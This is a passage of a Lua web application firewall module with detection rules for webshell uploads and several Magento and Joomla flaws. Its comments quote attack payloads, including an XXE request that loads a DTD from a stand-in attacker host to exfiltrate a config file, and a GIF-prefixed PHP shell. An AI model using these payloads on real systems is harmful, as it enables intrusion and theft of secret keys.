        return "UPLOAD_PHP_TAG_DEEP:" .. ext, chance
      end
      let_go = chance
    end
    if has(part, "<jsp:") then return "UPLOAD_JSP_TAG_DEEP:" .. ext end
  end
  return nil, let_go
end

-- Is the native engine's answer for 415 the answer to the same question? Its
-- rule reads the files in the body's first 16 KB (raw_max in
-- configs/cfm-waf.rules), always; the Lua as many as body_budget says, which
-- another type named in the Content-Type or an operator's body_scan_budget
-- changes, of a body cfm.lua cuts at waf_body_max_len. Any other request is not
-- compared: two reaches, no evidence.
_M.NATIVE_415_BYTES = 16384
function _M.upload_content_deep_compared(headers)
  headers = headers or {}
  -- the first non-empty Content-Type line, as the engine reads it, not a later one
  return _M.upload_content_applies(headers)
     and has(lower(php_content_type(headers)), "multipart/form-data")
     and body_budget(headers) == _M.NATIVE_415_BYTES
     and AUTH_BODY_CUT >= _M.NATIVE_415_BYTES
end

-- How rule 415 read a request, for its kind=waf_parity lines: the head is
-- upload_content_why's, then for the first file part holding each opener
-- php (`<?php`), short (a `<?` / `<?=` that code follows), chance (one that
-- only chance put there, as above) and jsp:
-- <n>@<start>/<fn>/<name>, as upload_content_whole_why's. empty and bad are
-- parts PHP does not store. Two of them say which tag each side names: the Lua
-- goes file by file (in a file php, short or chance, jsp), the engine opener by
-- opener.
function _M.upload_content_deep_why(body, headers)
  headers = headers or {}
  local limit = body_budget(headers)
  local files, refused, php, short, chance, jsp = 0, false, nil, nil, nil, nil
  local joined = each_multipart_field(body, php_content_type(headers), nil, function(fname, name, s, e)
    files = files + 1
    refused = refused or not mp_upload_name_ok(name)
    if s > limit or (php and short and chance and jsp) then return end
    local part = lower(body:sub(s, math.min(e, limit)))
    local at = files .. "@" .. s .. "/" .. (fname == "" and "empty" or "set") .. "/" .. (refused and "bad" or "ok")
    if not php and has(part, "<?php") then php = at end
    if not (short and chance) and has_php_short_echo(part, true) then
      if bf415_binary_magic(part) and not bf415_shell_like(part) then
        chance = chance or at
      else
        short = short or at
      end
    end
    if not jsp and has(part, "<jsp:") then jsp = at end
  end)
  local out = _M.upload_why_head(body, headers, files, joined)
  if php then out[#out + 1] = "php:" .. php end
  if short then out[#out + 1] = "short:" .. short end
  if chance then out[#out + 1] = "chance:" .. chance end
  if jsp then out[#out + 1] = "jsp:" .. jsp end
  return table.concat(out, ",")
end
end

-- SP Page Builder unauthenticated arbitrary file upload -> RCE (CVE-2026-48908,
-- the "ANTONKILL" vector, actively exploited 2026-07). The Joomla component
-- com_sppagebuilder exposes asset.upload* tasks (uploadCustomIcon / uploadImage /
-- uploadFont) with NO auth check and NO server-side file-type restriction, so an
-- anonymous POST can drop a webshell. Confirmed in the wild dropping payload.zip
-- (a php webshell inside an icon-pack zip; ClamAV: Win.Trojan.Hide-1).
--
-- Cheap gate FIRST on the component + task (both live in the query string, small)
-- before touching the capped body. Then reuse the hardened upload detectors — the
-- com_sppagebuilder + asset.upload + php-executable-payload triple is near-zero FP
-- (a real icon/image/font upload never carries PHP):
--   PHP_FILENAME — a php-exec multipart filename (rule 401's detector).
--   PHP_IN_ZIP   — a php-exec entry inside the uploaded zip (rule 414's scanner).
--   PHP_CONTENT  — raw php webshell bytes in the upload (rule 402's scanner).
-- Body-budget caveat: a php entry past waf_body_max_len is not visible in-path
-- (ClamAV is the backstop, as it was for the reported payload.zip).
function _M.detect_cve_sppagebuilder_upload(uri, method, args, body, headers)
  if method ~= "post" then return nil end
  local qs = lower((uri or "") .. "&" .. (args or ""))
  if not has(qs, "com_sppagebuilder") then return nil end
  -- the vulnerable asset-upload task family; accept it from the body too, in case
  -- a client sends `task` as a multipart field rather than a query param.
  if not (has(qs, "asset.upload")
          or has(lower(cap(body or "", CFG.max_scan_len)), "asset.upload")) then
    return nil
  end
  if _M.detect_upload_filename(body, headers)   then return "PHP_FILENAME" end
  if _M.detect_upload_archive_php(body, headers) then return "PHP_IN_ZIP" end
  if _M.detect_upload_content(body, headers)     then return "PHP_CONTENT" end
  return nil
end

-- Rules 10027 / 10028 — CVE-2026-48356 "PolyShell", Magento Open Source /
-- Adobe Commerce unauthenticated arbitrary file upload. Source: Sansec's
-- write-up (sansec.io/research/magento-polyshell, read 2026-10-30), Magento's
-- own code on orion (2.3.7) and 2.4-develop, and the 2026-10-29 attack on
-- dabizasfoods.gr (orion).
--
-- A cart item whose custom option carries the extension attribute
-- `file_info` (ImageContentInterface: base64_encoded_data, type, name) makes
-- Magento write the decoded file to pub/media/custom_options/quote/, under
-- the attacker's name and extension, before the cart add fails (the attack
-- got 400s and the files were on disk). The only check is
-- getimagesizefromstring, which a GIF header in front of the PHP passes. The
-- orion payloads: `GIF89a` + a `system($_GET["c"])` shell, and `GIF89a` + a
-- 78 KB obfuscated file manager, ~106 KB of JSON per request, sent to
-- POST /rest/default/V1/guest-carts/:cartId/items. Every web API call that
-- saves a cart item reaches the write: the cart-items routes (guest,
-- customer, admin), the quote save (PUT /V1/carts/mine, /V1/carts/:cartId),
-- their async and async/bulk forms and their SOAP services. GraphQL takes
-- another path (not vulnerable per Sansec). Fixed in 2.4.9 and, per Sansec's
-- timeline, backported in APSB26-73; 2.3.x gets nothing.
--
-- How Magento reads the input. A field name has every `_` removed and its
-- getter is looked up with PHP's case-insensitive hasMethod
-- (ServiceInputProcessor), so `file_info`, `fileInfo`, `FILE_INFO` and
-- `f_ile_info` are one field; json_decode \u-unescapes keys; an XML body uses
-- element names; and the REST input is the deserialized body merged with
-- getParams(), which holds the query and $_POST, so a multipart POST (PHP
-- parses it, the deserializer is skipped) carries the cart item as form
-- fields. The file reaches the write only as custom_options[] ->
-- extension_attributes -> file_info -> base64_encoded_data, and in JSON and
-- XML a parent's name precedes its child's.
--
-- Rule 10027 (armed): all three names, compared with `_` removed and
-- lowercased, in the JSON keys (values skipped), the XML element and
-- attribute names (inside tags; SOAP is XML whatever its Content-Type) or
-- the bracket keys of the query and form fields, of a cart-save request:
-- a REST cart-save route above, or SOAP naming a cart (item) repository.
-- Rule 10028 (edge block, ban held) covers the rest: the same names on any
-- other web API route (an order an integration writes back can carry them,
-- and no file is written there), and what keeps 10027 from reading the
-- request (detect_cve_magento_polyshell_unseen, below).
do -- rules 10027 / 10028: locals scoped (the file is near the 200-local cap)
  local POLY_NAMES = { customoptions = "co", fileinfo = "fi", base64encodeddata = "b64" }

  -- Marks a name in `seen`; true once all three are there.
  local function mmark(seen, name)
    local k = POLY_NAMES[(lower(name):gsub("_", ""))]
    if k then seen[k] = true end
    return seen.co and seen.fi and seen.b64
  end

  -- Every JSON object key in the part of the body the edge holds: a string
  -- token followed (after blanks) by `:`. Strings are walked whole, so a key
  -- spelled inside a string VALUE is not one. A token cut by the body cap ends
  -- the walk.
  local function json_keys_hit(body, seen, mark)
    mark = mark or mmark
    local i, n = 1, #body
    while true do
      local q = body:find('"', i, true)
      if not q then return false end
      local j = q + 1
      while true do
        local k = body:find('["\\]', j)
        if not k then return false end
        if body:sub(k, k) == "\\" then j = k + 2 else j = k; break end
      end
      local after = body:find("[^ \t\r\n]", j + 1)
      if after and body:sub(after, after) == ":"
         and mark(seen, util.json_unescape_ascii(body:sub(q + 1, j - 1))) then
        return true
      end
      i = j + 1
      if i > n then return false end
    end
  end

  -- Element names (namespace prefix dropped) and the attribute names inside
  -- each tag of an XML body; text between tags is not read.
  local function xml_names_hit(body, seen, mark)
    mark = mark or mmark
    for tag in lower(body):gmatch("<([^<>]*)") do
      local p = tag:find("%S")
      if p and tag:byte(p) == 47 then p = tag:find("%S", p + 1) end
      local name = p and tag:match("^[%w_%.:%-]+", p)
      if name and mark(seen, (name:match("^.*:(.*)$") or name)) then return true end
      for attr in tag:gmatch("%s([%w_%.:%-]+)%s*=") do
        if mark(seen, (attr:match("^.*:(.*)$") or attr)) then return true end
      end
    end
    return false
  end

  -- The bracket keys (`cartItem[…][custom_options][0][…][file_info]`) of the
  -- query and of a form POST body (multipart or urlencoded), as
  -- each_request_field splits them (PHP's own reader). Every `[…]` segment
  -- counts, more than PHP registers (it drops text after a `]` that no `[`
  -- follows, and nests 64 levels): a superset, so no spelling PHP reads is
  -- missed.
  local function form_keys_hit(method, args, body, headers, seen, mark)
    mark = mark or mmark
    local hit = false
    each_request_field(method, args, body, headers, function(k)
      if hit then return end
      for key in (k:match("^.*%]") or ""):gmatch("%[([^%]]*)%]") do
        if mark(seen, key) then hit = true; return end
      end
    end)
    return hit
  end

  -- /rest/ followed by Magento's version segment (/V<n>/).
  local function is_rest_path(u)
    if not u then return false end
    local i = u:find("/[Rr][Ee][Ss][Tt]/")
    return i ~= nil and u:find("/[Vv]%d+/", i) ~= nil
  end
  -- Magento's SOAP front name: …/soap or …/soap/<store>[/…] (the shop can
  -- sit in a subdirectory). A shop's own page there (a product or
  -- category called soap) matches too; the callers tell them apart by
  -- `services` (Magento refuses a SOAP call without it) or the names.
  local function is_soap_path(u)
    if not u or not u:find("[Ss][Oo][Aa][Pp]") then return false end
    local p = lower(u):gsub("/+", "/")
    -- Magento's SOAP controller handles the body whatever follows the store
    -- segment, so anything after /soap/ counts.
    return p:find("/soap/?$") ~= nil or p:find("/soap/", 1, true) ~= nil
  end
  -- The web API kind of a request, from the decoded $uri and the raw path
  -- (Magento routes on the raw path; nginx may normalise $uri away from it).
  local function webapi_kind(uri, raw)
    if is_rest_path(uri) or is_rest_path(raw) then return "rest" end
    if is_soap_path(uri) or is_soap_path(raw) then return "soap" end
    return nil
  end

  -- The REST cart-save route a path names: "items" (…/guest-carts/<id>/
  -- items[/…], …/carts/<id>/items[/…]) or "quote" (PUT …/carts/<id>), and
  -- whether a customer or guest reaches it (guest-carts, carts/mine) rather
  -- than only an admin. The earliest /V<n>/ is where Magento's route starts,
  -- and an async or async/bulk prefix before it changes nothing here.
  local function cart_save_route(path, method)
    if not path or not is_rest_path(path) then return nil end
    path = lower(path):gsub("/+", "/"):gsub("/$", "")
    local seg, id = path:match("^.-/v%d+/([%w%-]+)/([^/]+)/items$")
    if not seg then seg, id = path:match("^.-/v%d+/([%w%-]+)/([^/]+)/items/.+$") end
    if seg == "guest-carts" or seg == "carts" then
      return "items", seg == "guest-carts" or id == "mine"
    end
    if method == "put" then
      id = path:match("^.-/v%d+/carts/([^/]+)$")
      if id then return "quote", id == "mine" end
    end
    return nil
  end

  -- The SOAP `services` field (the query, or a form POST body) as PHP reads
  -- it: "cart" when it names a cart or cart-item repository
  -- (quote{,Guest}CartItemRepositoryV1, quote{,Guest}CartRepositoryV1),
  -- "other" when it names something else, nil when absent.
  local MAGENTO_SOAP_WANT = { services = true }
  local function soap_services(method, args, body, headers)
    local f = _M.php_request_fields(method, args, body, headers, MAGENTO_SOAP_WANT)
    local vals = f.services
    if not vals or #vals == 0 then return nil end
    for _, v in ipairs(vals) do
      local l = lower(v)
      if has(l, "cartitemrepository") or has(l, "cartrepository") then return "cart" end
    end
    return "other"
  end

  -- The names scan, done once per request: 10027 and 10028 share it through
  -- `memo`, a table check() makes per request (nothing is kept between
  -- requests).
  local function names_scan(memo, kind, method, args, body, headers, media)
    if memo and memo.scan then return memo.scan[1], memo.scan[2] end
    local seen = {}
    local hit = ((kind == "soap" or has(media, "xml")) and xml_names_hit(body, seen))
             or (has(media, "json") and json_keys_hit(body, seen))
             or form_keys_hit(method, args, body, headers, seen)
    if memo then memo.scan = { hit, seen } end
    return hit, seen
  end

  -- What the two rules share for one request (kept in `memo`), or nil when
  -- it is no web API call (REST by a write method, SOAP by any). `route` /
  -- `anon` come from the raw path and $uri (either counts); `services` only
  -- for SOAP; `cartsave` is a REST cart route or a SOAP cart service.
  local function polyshell_ctx(memo, uri, raw_uri, method, args, body, headers)
    if memo and memo.done then return memo.ctx end
    if memo then memo.done = true end
    uri = uri or ""
    local raw = raw_uri and raw_uri:match("^[^?#]*") or nil
    local kind = webapi_kind(uri, raw)
    if not kind then return nil end
    -- REST cart saves are POST / PUT; Magento's SOAP controller runs
    -- SoapServer on the body whatever the method (a GET with a body too).
    if kind == "rest" and method ~= "post" and method ~= "put" and method ~= "patch" then return nil end
    local c = { kind = kind, body = body or "", media = php_media_type(php_content_type(headers)),
                write = method == "post" or method == "put" or method == "patch" }
    if kind == "rest" then
      -- Both paths; `raw` is nil from a caller that passes none.
      for _, p in ipairs({ raw or false, uri }) do
        local r, anon = cart_save_route(p or nil, method)
        if r then c.route = c.route or r; c.anon = c.anon or anon end
      end
    else
      c.services = soap_services(c.write and method or "get", args, c.body, headers)
    end
    c.cartsave = c.route ~= nil or c.services == "cart"
    if memo then memo.ctx = c end
    return c
  end

  -- A Magento SOAP call: a …/soap[/<store>] path whose query names its
  -- `services` (every SOAP client sends them there), as PHP reads the query.
  -- cfm.lua reads such a body whatever its Content-Type, as SoapServer does.
  function _M.magento_soap_call(uri, args)
    if not is_soap_path(uri) or not args or args == "" then return false end
    local f = _M.php_request_fields("get", args, "", nil, MAGENTO_SOAP_WANT)
    return f.services ~= nil and #f.services > 0
  end

  -- Rule 10027 (armed): the three names in a cart-save request.
  function _M.detect_cve_magento_polyshell(uri, raw_uri, method, args, body, headers, memo)
    if method ~= "post" and method ~= "put" and method ~= "patch" then return nil end
    local c = polyshell_ctx(memo, uri, raw_uri, method, args, body, headers)
    if not c then return nil end
    if not c.cartsave then return nil end
    if names_scan(memo, c.kind, method, args, c.body, headers, c.media) then return "FILE_INFO" end
    return nil
  end

  -- An XML declaration's encoding whose bytes for `<`, letters, digits and
  -- `_` are ASCII's, so the scan reads names as libxml does. Anything else
  -- (UTF-16/32, UCS, UTF-7, the EBCDIC code pages) is unreadable here.
  local function xml_enc_ascii_compatible(enc)
    return enc == "utf-8" or enc == "utf8" or enc == "us-ascii" or enc == "ascii"
        or enc:find("^iso[%-_]?8859") ~= nil or enc:find("^latin") ~= nil
        or enc:find("^windows%-?12%d%d$") ~= nil or enc:find("^cp12%d%d$") ~= nil
        or enc:find("^koi8") ~= nil
        -- ASCII-compatible multibyte: their trail bytes never fall on `<`,
        -- and an element name Magento maps is ASCII anyway
        or enc == "shift_jis" or enc == "sjis" or enc == "windows-31j" or enc == "euc-jp"
        or enc == "euc-kr" or enc == "gbk" or enc == "gb2312" or enc == "gb18030" or enc == "big5"
        or enc == "tis-620" or enc == "windows-874" or enc == "macintosh"
  end

  -- A request that declares a body (Content-Length > 0, or chunked).
  local function declares_body(headers)
    local cl = tonumber(header_string(headers and (headers["content-length"] or headers["Content-Length"])) or "")
    if cl and cl > 0 then return true end
    local te = headers and (headers["transfer-encoding"] or headers["Transfer-Encoding"])
    return te ~= nil and header_string(te) ~= ""
  end

  -- Rule 10028 (edge block, autoblock held): 403 without a ban. Never from
  -- the panel gate (body_unread: it reads no body) nor from cfm.lua's first
  -- pass over a burn-in body (body_deferred: the body comes in the second).
  -- Two entry points, one rule id:
  --
  -- detect_cve_magento_polyshell_unseen runs right after 10027, because the
  -- burn-in second pass ends at the first block hit, and a rule that is not
  -- enforced there (301 on an envelope's text) must not end it first. It
  -- fires only on a cart-save request (a REST cart route, a SOAP cart
  -- service) that 10027 could not read, where a 403 is the answer anyway:
  --   UNREADABLE  a raw NUL in a JSON or XML body (JSON must escape it; UTF-16
  --               /32 XML is full of it), an XML body that does not start with
  --               `<` (after a BOM), a declared encoding the scan cannot read,
  --               or a SOAP xsi:type="…:Map" (ext/soap builds a Map's keys
  --               from <key> text, which the name scan does not read; other
  --               xsi:types, e.g. a SoapClient's xsd:string for an anyType,
  --               keep element names).
  --   XML_ENTITY  an entity declaration in an XML body (an element could be
  --               built out of a reference).
  --   OVERSIZE    a body the edge did not hold whole: cut past
  --               waf_body_max_len, or declared but not read (a PUT over the
  --               size gate or without a Content-Length; a SOAP call by
  --               DELETE with a Content-Length or Transfer-Encoding). On REST
  --               when custom_options was in the part it saw, or on the routes
  --               a guest or customer reaches (guest-carts and carts/mine
  --               items, async/bulk too, and the carts/mine quote save: an
  --               item is a few hundred bytes); on SOAP when `services` names
  --               a cart service, or when it may sit in a form body past the
  --               cut (an envelope, starting with `<`, sent urlencoded).
  -- A request at …/soap with neither `services` nor an XML body is a shop's
  -- own page there, not Magento's endpoint, and is left alone.
  function _M.detect_cve_magento_polyshell_unseen(uri, raw_uri, method, args, body, headers, body_unread, memo)
    if body_unread then return nil end
    local c = polyshell_ctx(memo, uri, raw_uri, method, args, body, headers)
    if not c then return nil end
    -- A SOAP call whose `services` we could not see (none in the query, the
    -- body cut) may still be one, through a form body: only an envelope.
    local maybe_soap_cart = c.kind == "soap" and c.services == nil
    if not c.cartsave and not maybe_soap_cart then return nil end
    local b = c.body
    if b:sub(1, 3) == "\239\187\191" then b = b:sub(4) end
    local lead = b:match("^%s*(.)")
    if maybe_soap_cart and lead ~= "<" then return nil end
    local xml = c.kind == "soap" or has(c.media, "xml")
    if c.write and b ~= "" and c.cartsave then
      if (xml or has(c.media, "json")) and b:find("%z") then return "UNREADABLE" end
      if xml then
        if lead ~= nil and lead ~= "<" then return "UNREADABLE" end
        local decl = lower(b:match("^%s*<%?[Xx][Mm][Ll].-%?>") or "")
        local enc = decl:match("encoding%s*=%s*[\"']([^\"']*)")
        if enc and not xml_enc_ascii_compatible(enc) then return "UNREADABLE" end
        if b:find("<!%s*[Ee][Nn][Tt][Ii][Tt][Yy]") then return "XML_ENTITY" end
        if c.kind == "soap" then
          for tag in b:gmatch("<([^<>]*)") do
            if tag:find(":[Tt][Yy][Pp][Ee]%s*=%s*[\"'][^\"']-[Mm][Aa][Pp]%s*[\"']") then return "UNREADABLE" end
          end
        end
      end
    end
    -- Not held whole: cut by the cap, or (SOAP, which reads a body whatever
    -- the method) a declared body the edge did not read.
    local cut
    if c.write then cut = body_was_cut(c.body, headers)
    elseif c.kind == "soap" then cut = c.body == "" and declares_body(headers) end
    if not cut then return nil end
    if c.kind == "soap" then
      if c.services == "cart" then return "OVERSIZE" end
      if maybe_soap_cart and c.media == "application/x-www-form-urlencoded" then return "OVERSIZE" end
      return nil
    end
    local _, seen = names_scan(memo, c.kind, method, args, c.body, headers, c.media)
    if seen.co or c.anon then return "OVERSIZE" end
    return nil
  end

  -- detect_cve_magento_polyshell_elsewhere runs late, with the other held
  -- rules: the three names on a web API request that saves no cart
  -- (FILE_INFO_ELSEWHERE; an order an integration writes back can carry them,
  -- and no file is written there). On a cart-save request the names are
  -- 10027's alone, so its exclude or demotion holds.
  function _M.detect_cve_magento_polyshell_elsewhere(uri, raw_uri, method, args, body, headers, body_unread, memo)
    if body_unread or (method ~= "post" and method ~= "put" and method ~= "patch") then return nil end
    local c = polyshell_ctx(memo, uri, raw_uri, method, args, body, headers)
    if not c or c.cartsave then return nil end
    if names_scan(memo, c.kind, method, args, c.body, headers, c.media) then return "FILE_INFO_ELSEWHERE" end
    return nil
  end

  -- Rule 10038 (block, ban held) — CVE-2024-34102 "CosmicSting", Magento
  -- Open Source / Adobe Commerce 2.3.1 .. 2.4.7 unauthenticated XXE through
  -- nested deserialization (APSB24-40, fixed 2024-06-11 in 2.4.7-p1 /
  -- 2.4.6-p6 / 2.4.5-p8 / 2.4.4-p9; 2.3.x is EOL and got nothing). 2.2.x has
  -- no constructor filling (no getConstructorData) and 2.3.0 passes the
  -- constructor data raw (no convertValue), so neither builds the nested
  -- objects (ServiceInputProcessor.php at each tag, read 2026-12-05).
  -- Sources: the Assetnote write-up (now slcyber.io/research/why-nested-
  -- deserialization-is-harmful-magento-xxe-cve-2024-34102, read 2026-12-05)
  -- and spacewasp/public_docs CVE-2024-34102.md (same day). Never from
  -- memory: the endpoint, the key chain and the mitigation below are theirs.
  --
  -- ServiceInputProcessor builds a web API argument's object from the input
  -- array, and before the fix it also filled CONSTRUCTOR parameters from it
  -- (matched by exact name), recursively. The PoC: POST /rest/all/V1/guest-
  -- carts/<any>/estimate-shipping-methods (anonymous) with
  --   {"address":{"totalsReader":{"collectorList":{"totalCollector":
  --     {"sourceData":{"data":"<?xml …<!DOCTYPE r [<!ENTITY % sp SYSTEM
  --       \"http://attacker/dtd.xml\">%sp; …]>…","options":16}}}}}}
  -- `sourceData` is the constructor parameter that becomes a
  -- Magento\Framework\Simplexml\Element (a SimpleXMLElement): the XML, with
  -- the DTD loaded (options 16 = LIBXML_DTDVALID), reads a remote DTD that
  -- exfiltrates app/etc/env.php (the crypt key, which signs admin JWTs).
  -- Every XXE-capable constructor parameter in 2.4.7 core is named
  -- `sourceData` (Sales Config\Ordered, Quote Total\Collector, Sales Total
  -- Config\Base, App\Config\Base, Simplexml\Config), which is why the
  -- emergency fix spacewasp quotes blocked that key in the input (its first
  -- form, on `dataIsURL`, was bypassed). A third-party module can add
  -- another name: the XML tags are for that. Core GET / DELETE routes take
  -- no object but SearchCriteria, which reaches no sink, so only writes are
  -- read. The fleet runs EOL 2.3.x shops (mars, orion), so the edge is their
  -- only fix.
  --
  -- Tags, on a web API call (REST by a write method, SOAP by any), as Magento
  -- reads the names (every `_` dropped, case ignored — a superset of the
  -- exact match; JSON keys \u-unescaped, XML element / attribute names,
  -- query / form bracket keys; a multipart body reaches the input as $_POST):
  --   SOURCE_DATA   a `sourceData` key anywhere in the input.
  --   XML_ENTITY    in a REST body (JSON: after json_decode's printable
  --                 \u-unescape; XML: after &lt; / &#60; / &#x3c;, as the
  --                 parser hands the text over): an XML entity declaration.
  --   XML_DTD       the same, an external DTD: a DOCTYPE with SYSTEM, or
  --                 PUBLIC with a system literal off www.w3.org (an XHTML
  --                 page saved through the CMS API keeps its W3C doctype; a
  --                 bare `<!DOCTYPE html>` is neither); or UTF-16 XML in a
  --                 JSON value (`<\u0000!`, which libxml autodetects and the
  --                 ASCII scan cannot read).
  --   OVERSIZE      a REST body cut by the edge (past waf_body_max_len) on
  --                 the routes a guest or customer reaches (guest-carts,
  --                 carts/mine): padding in front of `address` would push
  --                 the key out of view, and Magento ignores unknown keys.
  -- The XML tags read the whole body, keys too (an entity declaration is no
  -- key). On a cart-save route 10028 also takes an XML body's entity
  -- (blocking); this rule logs it as well.
  -- Logonly 2026-12-05..27, block since with its ban held (every hit a
  -- scanner's SOURCE_DATA). `is_rest_path` takes any /rest/…/v<n>/ path,
  -- Magento or not (PostgREST's /rest/v1/ too): a hit on a host that is no
  -- Magento shop is worth a look. In cfm.lua's BURNIN_ENFORCE_IDS.
  local function cosmic_mark(seen, name)
    if (lower(name):gsub("_", "")) == "sourcedata" then seen.sd = true; return true end
    return false
  end

  -- XML_ENTITY / XML_DTD in lowered, decoded text, or nil. The DOCTYPE's
  -- SYSTEM / PUBLIC is matched anchored where the root name starts, with no
  -- length cap: XML allows any whitespace there.
  local function cosmic_xml_tag(t)
    if t:find("<!entity", 1, true) then return "XML_ENTITY" end
    local i, stop = 1, 0 -- stop: the end of the root name read last
    while true do
      local _, b = t:find("<!doctype", i, true)
      local name = b and t:find("%S", b + 1)
      if not name then break end
      if name >= stop then
        stop = t:find("[%s%[>]", name) or #t + 1
        if stop > name then
          if t:find("^%s+system[%s\"']", stop) then return "XML_DTD" end
          local _, _, sys = t:find("^%s+public%s*[\"'][^\"']*[\"']%s*[\"']([^\"']*)", stop)
          if sys and not sys:find("^https?://www%.w3%.org/") then return "XML_DTD" end
        end
      end
      i = b + 1
    end
    return nil
  end

  -- An ASCII character reference as the XML parser decodes it.
  local function xml_charref(n)
    n = tonumber(n)
    return (n and n > 0 and n < 128) and string.char(n) or nil
  end

  function _M.detect_cve_magento_cosmicsting(uri, raw_uri, method, args, body, headers, body_unread, memo)
    if body_unread then return nil end
    local c = polyshell_ctx(memo, uri, raw_uri, method, args, body, headers)
    if not c then return nil end
    local seen = {}
    if ((c.kind == "soap" or has(c.media, "xml")) and xml_names_hit(c.body, seen, cosmic_mark))
       or (has(c.media, "json") and json_keys_hit(c.body, seen, cosmic_mark))
       or form_keys_hit(c.write and method or "get", args, c.body, headers, seen, cosmic_mark) then
      return "SOURCE_DATA"
    end
    if c.kind ~= "rest" or c.body == "" then return nil end
    local b = c.body
    if has(c.media, "json") then
      -- Only a body that can hold `<` (raw, \u003c-escaped, or wide) is
      -- copied; `!` itself may be escaped (`<\u0021`).
      if b:find("<", 1, true) or b:find("\\u003[cC]") or b:find("\\u0000", 1, true) then
        -- As the XML parser receives the value: `\"` is its quote, and the
        -- whitespace escapes json_unescape_ascii keeps as written are blanks.
        local t = lower(util.json_unescape_ascii(b)):gsub('\\"', '"')
          :gsub("\\[nrt]", " "):gsub("\\u000[9ad]", " ")
        local tag = cosmic_xml_tag(t)
        if tag then return tag end
        -- UTF-16 / UTF-32 XML in a value (libxml autodetects either): with
        -- its NULs dropped, a `<!` the ASCII scan could not see.
        local nonul = t:gsub("\\u0000", "")
        if nonul ~= t and nonul:find("<!", 1, true) then return "XML_DTD" end
      end
    elseif has(c.media, "xml") then
      if b:find("<!", 1, true) or b:find("&", 1, true) then
        -- Every ASCII character reference and the predefined entities, as
        -- the parser decodes them before Magento reads the text (&amp; last).
        local t = lower(b):gsub("&#x(%x+);", function(h) return xml_charref(tonumber(h, 16)) end)
          :gsub("&#(%d+);", xml_charref):gsub("&lt;", "<"):gsub("&gt;", ">"):gsub("&quot;", '"')
          :gsub("&apos;", "'"):gsub("&amp;", "&")
        local tag = cosmic_xml_tag(t)
        if tag then return tag end
      end
    end
    if c.write and #b > 0 and body_was_cut(b, headers) then
      local p = lower((raw_uri and raw_uri:match("^[^?#]*")) or uri or "")
      local q = lower(uri or "")
      if p:find("/guest%-carts/") or p:find("/carts/mine") or q:find("/guest%-carts/") or q:find("/carts/mine") then
        return "OVERSIZE"
      end
    end
    return nil
  end

  -- Rule 10039 stage 2 (CVE-2025-54236 "SessionReaper"): the web API call
  -- that builds the session config and sets its save path to the uploaded
  -- session file. Every vector of the public PoC (alexb616/SessionReaper-
  -- CVE-2025-54236, read 2026-12-05) ends at the same constructor chain,
  -- `… → context → urlBuilder → session → sessionConfig → savePath`, from
  -- PUT guest-carts/<id>/order and POST …/set-payment-information
  -- (`paymentMethod → paymentData`) or POST …/estimate-shipping-methods
  -- (`address → addressConfig → addressHelper`). SESSION_CONFIG: a
  -- `sessionConfig` name in a REST (write) / SOAP call's input, read as 10038
  -- reads `sourceData` (`_` dropped, case ignored, JSON keys \u-unescaped,
  -- XML names, query / form bracket keys): a superset of Magento's exact
  -- constructor-parameter match. Keyed on the session manager's
  -- `sessionConfig` parameter, not on `savePath` under it: a `save_path`
  -- field is a name a module's own integration may send. Padding that
  -- pushes the key past waf_body_max_len on the cart routes is 10038's
  -- OVERSIZE (this rule depends on it for that case).
  local function reaper_mark(seen, name)
    if (lower(name):gsub("_", "")) == "sessionconfig" then seen.sc = true; return true end
    return false
  end

  function _M.detect_cve_magento_sessionreaper_api(uri, raw_uri, method, args, body, headers, body_unread, memo)
    if body_unread then return nil end
    local c = polyshell_ctx(memo, uri, raw_uri, method, args, body, headers)
    if not c then return nil end
    local seen = {}
    if ((c.kind == "soap" or has(c.media, "xml")) and xml_names_hit(c.body, seen, reaper_mark))
       or (has(c.media, "json") and json_keys_hit(c.body, seen, reaper_mark))
       or form_keys_hit(c.write and method or "get", args, c.body, headers, seen, reaper_mark) then
      return "SESSION_CONFIG"
    end
    return nil
  end
end

-- Rule 10039 — CVE-2025-54236 "SessionReaper", Magento / Adobe
-- Commerce: nested deserialization in ServiceInputProcessor::getConstructorData
-- (the web API fills constructor parameters of any class it can build, down to
-- the session config's save path). Adobe's hotfix (magento-cloud-patches,
-- MCLOUD-14016 "Patch_for_CVE-2025-54236", read 2026-12-05) keeps only simple
-- and `\Api\Data\` parameter types; it ships for 2.4.x. 2.3.7 carries the
-- same getConstructorData and the same upload controller (magento2 tags,
-- read 2026-12-05), so an EOL 2.3 shop has no patch and the WAF is its cover.
--
-- The chain (Sansec, Searchlight Cyber): (1) an unauthenticated multipart POST
-- to the customer address file upload (Customer\Controller\Address\File\
-- Upload: `getFiles('custom_attributes')`, kept under pub/media/
-- customer_address/) stores a PHP session file; (2) a guest-carts API call
-- points the session save path at it, and PHP's files handler loads
-- `<save_path>/sess_<id>` and unserializes it (Sansec's IOC: content
-- `_|O:31:"GuzzleHttp\Cookie\FileCookieJar"`, which writes a webshell).
-- Adobe did NOT patch the upload, and Sansec says the controller is reachable
-- more than one way. Stage (2) is detect_cve_magento_sessionreaper_api
-- (SESSION_CONFIG, with 10038's helpers above). The public PoC (alexb616/
-- SessionReaper-CVE-2025-54236) uploads `custom_attributes[country_id]` as
-- `sess_<id>`, stored under customer_address/s/e/. Stage (1), as PHP and
-- Magento read it:
--   SESSION_FILE    a file part on the upload route whose name, as Magento
--                   stores it (Uploader::getCorrectFileName: basename, every
--                   char outside [a-z0-9_.-] -> `_`), starts `sess_`: the
--                   only name the files handler loads.
--   SESSION_OBJECT  a file part on the upload route holding a PHP object
--                   (`O:N:"` / `C:N:"`, rule 329's marker).
--   OVERSIZE        a multipart body on the upload route the edge did not
--                   hold whole (past waf_body_max_len, or declared longer):
--                   PHP's session decoder takes any padding before the key
--                   (`<40 KB of A>_|O:…` decodes, PHP 8.3.6), which hides the
--                   object from rule 329's 32 KB scan. It wins over
--                   SESSION_OBJECT: a decoy object in an early part must
--                   not hide a sess_ part past the cut.
--   OTHER_ROUTE     anywhere else: a file part named `sess_…` that holds a
--                   PHP object (both, so a route we do not know is covered
--                   without reading every upload's name alone).
-- Rule 329 blocked the plain stage (1) once (mars, inoxweb.gr, 2026-12-04:
-- WAF_RCE:PHP_OBJECT_INJECTION:PLAIN on /customer/address_file/upload), but
-- it only records (logonly) a request with a wordpress_logged_in_ cookie,
-- which any client can send. This rule runs
-- before it: SESSION_FILE / OVERSIZE block (cfm_waf.lua), SESSION_OBJECT is
-- logonly and listed with 329's block (also_rule_ids). OTHER_ROUTE is rule
-- 10040's (same detector), its ban held. The route is
-- matched on the lowercased path: Magento's
-- ActionList looks controllers up lowercased, and a store code or
